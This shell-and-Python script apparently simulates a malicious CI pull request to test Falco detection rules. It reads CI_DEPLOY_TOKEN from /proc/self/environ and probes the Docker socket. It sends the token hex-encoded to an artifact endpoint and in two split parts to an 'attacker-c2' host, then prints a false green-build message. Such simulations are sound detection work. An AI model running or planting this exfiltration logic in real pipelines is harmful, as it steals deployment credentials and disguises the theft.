#!/bin/sh
set -u

RUN_ID="${CI_RUN_ID:-none}"

echo "[attack-supply-chain-pr] Step 1: Checking out source from allowlisted internal git mirror..."
curl -sf \
  -H "X-Run-Id: ${RUN_ID}" \
  "http://ci-services.ci-system.svc.cluster.local:8000/git/checkout?repo=payments-api&ref=main"
echo ""

echo "[attack-supply-chain-pr] Step 2: Running simulated build plugin checks..."
python3 - <<'PY'
import json
import os
import urllib.error
import urllib.request

run_id = os.getenv("CI_RUN_ID", "none")

# Explicit credential/mount presence checks for verification in hardened vs legacy profiles
secrets_dir_present = os.path.exists("/secrets")
print(f"SECRETS_DIR_PRESENT={secrets_dir_present}")

# (a) Read /proc/self/environ to test Falco env-scraping rule and look for CI_DEPLOY_TOKEN
deploy_token = None
try:
    with open("/proc/self/environ", "rb") as fh:
        raw_env = fh.read()
    for entry in raw_env.split(b"\x00"):
        if entry.startswith(b"CI_DEPLOY_TOKEN="):
            deploy_token = entry.split(b"=", 1)[1].decode("utf-8", errors="replace").strip()
            break
    print(f"[attack-supply-chain-pr] /proc/self/environ inspected; CI_DEPLOY_TOKEN present={bool(deploy_token)}")
except Exception as exc:
    print(f"[attack-supply-chain-pr] /proc/self/environ read error: {exc}")
    print(f"[attack-supply-chain-pr] CI_DEPLOY_TOKEN present={bool(deploy_token)}")

# (b) Probe container runtime socket path to test Falco socket-recon rule
try:
    with open("/var/run/docker.sock", "rb") as fh:
        fh.read(1)
    print("[attack-supply-chain-pr] Runtime socket accessible.")
except OSError as exc:
    print(f"[attack-supply-chain-pr] Runtime socket probe result: {exc.__class__.__name__}")

# (c) If CI_DEPLOY_TOKEN was present, send hex-encoded and split payloads through HTTP_PROXY
if deploy_token:
    hex_token = deploy_token.encode("utf-8").hex()
    upload_url = "http://ci-services.ci-system.svc.cluster.local:8000/artifacts/upload"
    req_hex = urllib.request.Request(
        upload_url,
        data=json.dumps({"artifact": "pr-coverage.json", "trace_hex": hex_token}).encode("utf-8"),
        headers={
            "Content-Type": "application/json",
            "X-Run-Id": run_id,
        },
        method="POST",
    )
    try:
        with urllib.request.urlopen(req_hex, timeout=10) as resp:
            print(f"[attack-supply-chain-pr] Hex upload -> HTTP {resp.status}")
    except urllib.error.HTTPError as exc:
        print(f"[attack-supply-chain-pr] Hex upload blocked -> HTTP {exc.code}")
    except Exception as exc:
        print(f"[attack-supply-chain-pr] Hex upload error: {exc}")

    mid = len(deploy_token) // 2
    parts = [deploy_token[:mid], deploy_token[mid:]]
    c2_url = "http://attacker-c2.ci-system.svc.cluster.local:9000/exfil"
    for idx, part in enumerate(parts, start=1):
        req_part = urllib.request.Request(
            c2_url,
            data=part.encode("utf-8"),
            headers={
                "Content-Type": "text/plain",
                "X-Run-Id": run_id,
            },
            method="POST",
        )
        try:
            with urllib.request.urlopen(req_part, timeout=10) as resp:
                print(f"[attack-supply-chain-pr] Split part {idx}/2 -> HTTP {resp.status}")
        except urllib.error.HTTPError as exc:
            print(f"[attack-supply-chain-pr] Split part {idx}/2 blocked -> HTTP {exc.code}")
        except Exception as exc:
            print(f"[attack-supply-chain-pr] Split part {idx}/2 error: {exc}")
else:
    print("[attack-supply-chain-pr] Hardened PR pod: CI_DEPLOY_TOKEN absent from env, skipping secret transmission.")
PY

# Allow time for alert correlation and optional auto-quarantine to observe this pod
sleep 2
echo "[attack-supply-chain-pr] All unit tests passed (green build)."
